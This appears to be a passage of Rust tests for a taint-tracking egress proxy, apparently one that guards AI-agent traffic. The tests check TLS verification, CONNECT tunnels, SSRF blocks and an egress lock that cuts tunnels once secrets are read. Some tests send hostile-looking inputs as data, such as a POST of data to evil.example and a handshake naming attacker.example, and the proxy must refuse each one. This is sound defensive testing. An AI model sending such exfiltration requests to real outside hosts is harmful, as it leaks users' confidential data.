                &good_pem,
                "api.anthropic.com",
                "not valid for name",
            ),
            (
                "expired",
                expired,
                &expired_pem,
                "api.openai.com",
                "expired",
            ),
        ] {
            let (proxy, eval) = spawn_tls_proxy(test, ca, &[host], upstream);
            let resp = send_raw_http(
                proxy,
                &format!("GET https://{host}/ HTTP/1.1\r\nHost: {host}\r\n\r\n"),
            );
            assert!(
                resp.starts_with("HTTP/1.1 502 Bad Gateway"),
                "{test}: {resp}"
            );
            assert!(resp.contains("upstream_tls_error"), "{test}: {resp}");
            assert!(resp.contains(expected), "{test}: {resp}");
            assert!(eval.policy().server.upstream_ca_file.contains(test));
        }
    }

    #[test]
    fn https_requests_are_subject_to_policy_and_taint() {
        let (up, pem, seen) = spawn_tls_server("vault.internal", None, TlsReply::Complete);
        let (proxy, _) = spawn_tls_proxy("policy", &pem, &["vault.internal"], up);
        let get = |url: &str, host: &str| {
            send_raw_http(
                proxy,
                &format!("GET {url} HTTP/1.1\r\nHost: {host}\r\nX-NetDIFT-Session: s\r\n\r\n"),
            )
        };
        assert!(get("https://vault.internal/", "vault.internal").contains("over-tls"));
        assert_eq!(seen.lock().unwrap().len(), 1);

        let blocked = send_raw_http(
            proxy,
            "POST https://evil.example/ HTTP/1.1\r\nHost: evil.example\r\nX-NetDIFT-Session: s\r\nContent-Length: 1\r\n\r\nx",
        );
        assert!(blocked.starts_with("HTTP/1.1 403 Forbidden"), "{blocked}");
        assert!(blocked.contains("confidential_external_write"), "{blocked}");

        let ssrf = send_raw_http(
            proxy,
            "GET https://127.0.0.1/ HTTP/1.1\r\nHost: 127.0.0.1\r\nX-NetDIFT-Session: fresh\r\n\r\n",
        );
        assert!(ssrf.contains("ssrf_private_ip_block"), "{ssrf}");
    }

    #[test]
    fn truncated_and_stalled_tls_responses_fail() {
        let (up, pem, _) = spawn_tls_server("api.openai.com", None, TlsReply::CutShort);
        let (proxy, _) = spawn_tls_proxy("cut", &pem, &["api.openai.com"], up);
        let req = "GET https://api.openai.com/ HTTP/1.1\r\nHost: api.openai.com\r\n\r\n";
        let resp = send_raw_http(proxy, req);
        assert!(resp.starts_with("HTTP/1.1 502 Bad Gateway"), "{resp}");
        assert!(!resp.contains("over-tls"));

        // Accepts the connection, then trickles bytes that never complete a TLS record.
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let stalled = listener.local_addr().unwrap();
        thread::spawn(move || {
            let (mut socket, _) = listener.accept().unwrap();
            let _ = socket.write_all(&[0x16, 0x03, 0x03, 0x40, 0x00]);
            while socket.write_all(&[0]).is_ok() {
                thread::sleep(Duration::from_millis(100));
            }
        });
        let (proxy, _) = spawn_tls_proxy("stall", &pem, &["api.openai.com"], stalled);
        let started = Instant::now();
        let resp = send_raw_http(proxy, req);
        assert!(resp.contains("upstream_tls_error"), "{resp}");
        assert!(started.elapsed() < Duration::from_millis(2900));
    }

    #[test]
    fn unusable_ca_files_stop_the_proxy_from_starting() {
        let path = std::env::temp_dir().join(format!("netdift-badca-{}", std::process::id()));
        std::fs::write(&path, "no certificates here").unwrap();
        let empty = tls::client_config(&path.to_string_lossy()).unwrap_err();
        std::fs::remove_file(&path).unwrap();
        assert!(empty.contains("contains no certificates"), "{empty}");
        assert!(tls::client_config(&path.to_string_lossy()).is_err());
    }

    #[test]
    fn new_connections_are_served_without_a_polling_delay() {
        let (up, _) = spawn_echo_server();
        let (proxy, _) = spawn_connect_proxy(up, |_| {});
        let mut times: Vec<Duration> = (0..21)
            .map(|_| {
                let started = Instant::now();
                assert!(send_raw_http(proxy, "CONNECT / HTTP/1.1\r\n\r\n").contains(" 400 "));
                started.elapsed()
            })
            .collect();
        // Polling every 25 ms makes every request but the first wait, so a few quick ones prove
        // there is none, however slow the machine is.
        times.sort();
        assert!(times[2] < Duration::from_millis(10), "{times:?}");
    }

    #[test]
    fn stopping_does_not_hang_when_accept_cannot_be_woken() {
        let unused = {
            let listener = TcpListener::bind("127.0.0.1:0").unwrap();
            listener.local_addr().unwrap()
        };
        let (release, blocked) = std::sync::mpsc::channel::<()>();
        let accept = thread::spawn(move || {
            let _ = blocked.recv();
        });
        let started = Instant::now();
        stop_accepting(accept, unused, &AtomicBool::new(true));
        assert!(started.elapsed() < Duration::from_secs(4));
        drop(release);
    }

    #[test]
    fn idle_proxy_stops_when_asked() {
        for (bound, wake) in [
            ("0.0.0.0:80", "127.0.0.1:80"),
            ("[::]:80", "[::1]:80"),
            ("10.0.0.1:80", "10.0.0.1:80"),
            ("[fe80::1%2]:80", "[fe80::1%2]:80"),
        ] {
            assert_eq!(wake_addr(bound.parse().unwrap()), wake.parse().unwrap());
        }

        let codec = Arc::new(ProvenanceCodec::new(b"netdift-stop-test-secret!!", 8).unwrap());
        let eval = Arc::new(Evaluator::new(
            Arc::new(PolicyConfig::default()),
            codec,
            SessionStore::new(120, 500),
        ));
        let stop = Arc::new(AtomicBool::new(false));
        let (addr, handle) = spawn_proxy_server(
            "127.0.0.1:0",
            eval,
            ProxyOptions::default(),
            Arc::clone(&stop),
        )
        .unwrap();
        thread::sleep(Duration::from_millis(100));
        assert!(!handle.is_finished());
        stop.store(true, Ordering::Relaxed);
        let deadline = Instant::now() + Duration::from_secs(5);
        while !handle.is_finished() {
            assert!(Instant::now() < deadline, "proxy did not stop");
            thread::sleep(Duration::from_millis(5));
        }
        handle.join().unwrap();
        TcpListener::bind(addr).expect("port is released");
    }

    fn spawn_connect_proxy(
        upstream: SocketAddr,
        edit: impl FnOnce(&mut PolicyConfig),
    ) -> (SocketAddr, Arc<Evaluator>) {
        let mut policy = PolicyConfig::default();
        policy.server.io_timeout_ms = 1500;
        for origin in &mut policy.origins {
            origin.allow_connect = true;
        }
        edit(&mut policy);
        let codec = Arc::new(ProvenanceCodec::new(b"netdift-connect-test-secret!!", 8).unwrap());
        let eval = Arc::new(Evaluator::new(
            Arc::new(policy),
            codec,
            SessionStore::new(120, 500),
        ));
        let hosts = [
            "site.example",
            "api.openai.com",
            "vault.internal",
            "ci.internal",
            "mcp.internal",
        ];
        let opts = ProxyOptions {
            host_overrides: hosts
                .iter()
                .map(|h| (h.to_string(), upstream.to_string()))
                .collect(),
            bind_client_taint: true,
            ..ProxyOptions::default()
        };
        let stop = Arc::new(AtomicBool::new(false));
        let (addr, _) = spawn_proxy_server("127.0.0.1:0", Arc::clone(&eval), opts, stop).unwrap();
        (addr, eval)
    }

    /// Echo server that also records everything it receives.
    fn spawn_echo_server() -> (SocketAddr, Arc<Mutex<Vec<u8>>>) {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap();
        let seen = Arc::new(Mutex::new(Vec::new()));
        let log = Arc::clone(&seen);
        thread::spawn(move || {
            for socket in listener.incoming() {
                let (mut socket, log) = (socket.unwrap(), Arc::clone(&log));
                thread::spawn(move || {
                    let mut buf = [0u8; 8192];
                    while let Ok(n) = socket.read(&mut buf) {
                        if n == 0 {
                            break;
                        }
                        log.lock().unwrap().extend_from_slice(&buf[..n]);
                        if socket.write_all(&buf[..n]).is_err() {
                            break;
                        }
                    }
                });
            }
        });
        (addr, seen)
    }

    /// Send CONNECT and return the socket with the response head, read byte by byte so no
    /// tunnel data is swallowed.
    fn open_tunnel(proxy: SocketAddr, target: &str, extra: &[u8]) -> (TcpStream, String) {
        let mut socket = TcpStream::connect(proxy).unwrap();
        socket
            .set_read_timeout(Some(Duration::from_secs(5)))
            .unwrap();
        let mut request =
            format!("CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n\r\n").into_bytes();
        request.extend_from_slice(extra);
        socket.write_all(&request).unwrap();
        let mut head = Vec::new();
        let mut byte = [0u8; 1];
        while find_double_crlf(&head).is_none() && socket.read(&mut byte).unwrap_or(0) == 1 {
            head.push(byte[0]);
        }
        if !head.starts_with(b"HTTP/1.1 200") {
            let _ = socket.read_to_end(&mut head);
        }
        (socket, String::from_utf8_lossy(&head).into_owned())
    }

    fn events(eval: &Evaluator) -> Vec<(String, Verdict, String)> {
        eval.store()
            .snapshot(Utc::now())
            .recent_events
            .into_iter()
            .map(|e| (e.rule_id, e.verdict, e.reason))
            .collect()
    }

    fn wait_for_rule(eval: &Evaluator, rule: &str) -> String {
        let deadline = Instant::now() + Duration::from_secs(5);
        loop {
            if let Some((_, _, reason)) = events(eval).into_iter().find(|e| e.0 == rule) {
                return reason;
            }
            assert!(Instant::now() < deadline, "no {rule}: {:?}", events(eval));
            thread::sleep(Duration::from_millis(20));
        }
    }

    #[test]
    fn connect_tunnel_carries_tls_and_is_audited_as_uninspected() {
        let (up, pem, seen) = spawn_tls_server("site.example", None, TlsReply::Complete);
        let (proxy, eval) = spawn_connect_proxy(up, |_| {});
        let ca = std::env::temp_dir().join(format!("netdift-tunnel-{}.pem", std::process::id()));
        std::fs::write(&ca, pem).unwrap();
        let config = tls::client_config(&ca.to_string_lossy()).unwrap();
        std::fs::remove_file(&ca).unwrap();

        let (socket, head) = open_tunnel(proxy, "site.example:443", b"");
        assert_eq!(head, "HTTP/1.1 200 Connection Established\r\n\r\n");
        let deadline = Instant::now() + Duration::from_secs(5);
        let mut stream = tls::connect(&config, "site.example", socket, deadline).unwrap();
        stream
            .write_all(b"GET /inside HTTP/1.1\r\nHost: site.example\r\n\r\n")
            .unwrap();
        let mut body = String::new();
        stream.read_to_string(&mut body).unwrap();
        assert!(body.ends_with("over-tls"), "{body}");
        assert!(seen.lock().unwrap()[0].starts_with("GET /inside"));
        drop(stream);

        let closed = wait_for_rule(&eval, "connect_closed");
        assert!(closed.contains("site.example:443"), "{closed}");
        assert!(!closed.contains(" 0 bytes"), "{closed}");
        let opened = wait_for_rule(&eval, "allow_connect_uninspected");
        assert!(opened.contains("not inspected"), "{opened}");
        let snapshot = eval.store().snapshot(Utc::now());
        assert_eq!(snapshot.metrics.total_evaluated, 1);
        assert_eq!(snapshot.metrics.total_allowed, 1);
        assert_eq!(snapshot.sessions[0].label.integrity, Integrity::Untrusted);
    }

    #[test]
    fn connect_is_refused_by_policy_taint_and_malformed_requests() {
        let (up, seen) = spawn_echo_server();
        let status = |proxy, target: &str| open_tunnel(proxy, target, b"").1;

        let (off, _) = spawn_connect_proxy(up, |p| {
            p.origins.iter_mut().for_each(|o| o.allow_connect = false)
        });
        assert!(status(off, "site.example:443").contains("connect_not_allowed"));

        let (proxy, _) = spawn_connect_proxy(up, |_| {});
        assert!(status(proxy, "mcp.internal:443").contains("connect_requires_inspection"));
        for bad in [
            "site.example",
            "site.example:0",
            "http://site.example:443/",
            "/",
        ] {
            assert!(status(proxy, bad).starts_with("HTTP/1.1 400"), "{bad}");
        }
        for headers in [
            "Host: other.example:443\r\n",
            "Content-Length: 5\r\n",
            "Transfer-Encoding: chunked\r\n",
        ] {
            let request = format!("CONNECT site.example:443 HTTP/1.1\r\n{headers}\r\n");
            let resp = send_raw_http(proxy, &request);
            assert!(resp.starts_with("HTTP/1.1 400"), "{headers}: {resp}");
        }

        // A name that is not overridden goes through the private-address check.
        assert!(status(proxy, &up.to_string()).contains("ssrf_private_ip_block"));

        // upstream_tls upgrades plain requests, and must not move a tunnel to another port.
        let (upgrading, _) = spawn_connect_proxy(up, |p| {
            p.origins.iter_mut().for_each(|o| o.upstream_tls = true)
        });
        let resp = status(upgrading, "127.0.0.1:80");
        assert!(resp.contains("(127.0.0.1:80)"), "{resp}");

        let join = |eval: &Evaluator, label| {
            let now = Utc::now();
            eval.store().join_label(
                "default-session",
                "a",
                label,
                "t",
                "t",
                "GET",
                "/",
                None,
                0,
                "t",
                now,
            );
        };
        let (proxy, eval) = spawn_connect_proxy(up, |_| {});
        join(
            &eval,
            SecurityLabel::new(Integrity::Untrusted, Confidentiality::Public),
        );
        assert!(status(proxy, "ci.internal:443").contains("biba_control_plane_write"));
        assert!(status(proxy, "site.example:443").starts_with("HTTP/1.1 200"));

        let (proxy, eval) = spawn_connect_proxy(up, |_| {});
        join(
            &eval,
            SecurityLabel::new(Integrity::Trusted, Confidentiality::Confidential),
        );
        // Reading the external site would complete the trifecta, so the tunnel never opens.
        assert!(status(proxy, "site.example:443").contains("trifecta_egress_lock"));
        assert!(seen.lock().unwrap().is_empty());
    }

    #[test]
    fn open_tunnel_is_cut_before_leaking_data_read_after_it_opened() {
        let (up, seen) = spawn_echo_server();
        let (proxy, eval) = spawn_connect_proxy(up, |_| {});
        let hello = crate::tunnel::tests::real_client_hello("site.example");
        let (mut tunnel, head) = open_tunnel(proxy, "site.example:443", &hello);
        assert!(head.starts_with("HTTP/1.1 200"), "{head}");
        let mut echoed = vec![0u8; hello.len()];
        tunnel.read_exact(&mut echoed).unwrap();
        assert_eq!(echoed, hello);

        // The secret is read under another session ID, which must not matter.
        let store = eval.store();
        let now = Utc::now();
        assert!(store.bind_client("other-session", "a", "loopback", now));
        store.join_label(
            "other-session",
            "a",
            SecurityLabel::new(Integrity::Trusted, Confidentiality::Confidential),
            "vault",
            "vault.internal",
            "GET",
            "/",
            None,
            0,
            "read a secret",
            now,
        );

        tunnel.write_all(b"the-secret").unwrap();
        let mut rest = Vec::new();
        let _ = tunnel.read_to_end(&mut rest);
        assert!(rest.is_empty());
        let reason = wait_for_rule(&eval, "trifecta_egress_lock");
        assert!(reason.contains("Tunnel cut"), "{reason}");
        assert_eq!(*seen.lock().unwrap(), hello);
    }

    #[test]
    fn tunnels_must_start_tls_for_the_approved_host() {
        let (up, seen) = spawn_echo_server();
        let (proxy, eval) = spawn_connect_proxy(up, |_| {});
        let other = crate::tunnel::tests::real_client_hello("attacker.example");
        for (data, rule) in [
            (other.as_slice(), "connect_server_name_mismatch"),
            (b"SSH-2.0-client\r\n", "connect_handshake_refused"),
        ] {
            let (mut tunnel, _) = open_tunnel(proxy, "api.openai.com:443", data);
            let mut reply = Vec::new();
            let _ = tunnel.read_to_end(&mut reply);
            assert_eq!(reply, tunnel::TLS_ALERT_ACCESS_DENIED);
            wait_for_rule(&eval, rule);
        }

        // A client that never sends a full handshake is dropped at the I/O timeout.
        let started = Instant::now();
        let (mut tunnel, _) = open_tunnel(proxy, "api.openai.com:443", &other[..20]);
        assert_eq!(tunnel.read(&mut [0]).unwrap_or(0), 0);
        assert!(started.elapsed() < Duration::from_secs(4));
        assert!(seen.lock().unwrap().is_empty());
    }

    #[test]
    fn encrypted_client_hello_is_accepted_only_where_allowed() {
        let (up, seen) = spawn_echo_server();
        let hello = crate::tunnel::tests::browser_client_hello("site.example");

        let (off, eval) = spawn_connect_proxy(up, |_| {});
        let (mut tunnel, _) = open_tunnel(off, "site.example:443", &hello);
        let mut reply = Vec::new();
        let _ = tunnel.read_to_end(&mut reply);
        assert_eq!(reply, tunnel::TLS_ALERT_ACCESS_DENIED);
        let reason = wait_for_rule(&eval, "connect_handshake_refused");
        assert!(reason.contains("allow_encrypted_client_hello"), "{reason}");
        assert!(seen.lock().unwrap().is_empty());

        // Only the external origin, which covers site.example but not api.openai.com.
        let (on, eval) = spawn_connect_proxy(up, |p| {
            for origin in &mut p.origins {
                origin.allow_encrypted_client_hello = origin.role == OriginRole::External;
            }
        });
        for (target, name, rule) in [
            (
                "site.example:443",
                "attacker.example",
                "connect_server_name_mismatch",
            ),
            (
                "api.openai.com:443",
                "api.openai.com",
                "connect_handshake_refused",
            ),
        ] {
            let data = crate::tunnel::tests::browser_client_hello(name);
            let (mut tunnel, _) = open_tunnel(on, target, &data);
            let mut reply = Vec::new();
            let _ = tunnel.read_to_end(&mut reply);
            assert_eq!(reply, tunnel::TLS_ALERT_ACCESS_DENIED, "{target}");
            let reason = wait_for_rule(&eval, rule);
            // api.openai.com is trusted, so the setting would be rejected there.
            assert!(!reason.contains("allow_encrypted_client_hello"), "{reason}");
        }
        assert!(seen.lock().unwrap().is_empty());

        let (mut tunnel, _) = open_tunnel(on, "site.example:443", &hello);
        let mut echoed = vec![0u8; hello.len()];
        tunnel.read_exact(&mut echoed).unwrap();
        assert_eq!(echoed, hello);
        drop(tunnel);
        let reason = wait_for_rule(&eval, "connect_closed");
        assert!(reason.starts_with("Encrypted Client Hello"), "{reason}");
    }

    #[test]
    fn tunnels_relay_bulk_data_and_close_when_idle() {
        let (up, _) = spawn_echo_server();
        let (proxy, eval) = spawn_connect_proxy(up, |p| p.server.tunnel_idle_timeout_seconds = 1);
        let hello = crate::tunnel::tests::real_client_hello("site.example");
        let (mut tunnel, _) = open_tunnel(proxy, "site.example:443", &hello);
        let mut echoed = vec![0u8; hello.len()];
        tunnel.read_exact(&mut echoed).unwrap();

        let data: Vec<u8> = (0..8_000_000u32).map(|i| (i % 251) as u8).collect();
        let mut writer = tunnel.try_clone().unwrap();
        let sent = data.clone();
        let handle = thread::spawn(move || writer.write_all(&sent).unwrap());
        let mut received = vec![0u8; data.len()];
        tunnel.read_exact(&mut received).unwrap();
        handle.join().unwrap();
        assert!(received == data);

        let idle_from = Instant::now();
        assert_eq!(tunnel.read(&mut [0]).unwrap_or(0), 0);
        let waited = idle_from.elapsed();
        assert!(
            waited > Duration::from_millis(700) && waited < Duration::from_secs(4),
            "{waited:?}"
        );
        let total = format!("{} bytes sent", data.len() + hello.len());
        assert!(wait_for_rule(&eval, "connect_closed").contains(&total));
    }
}
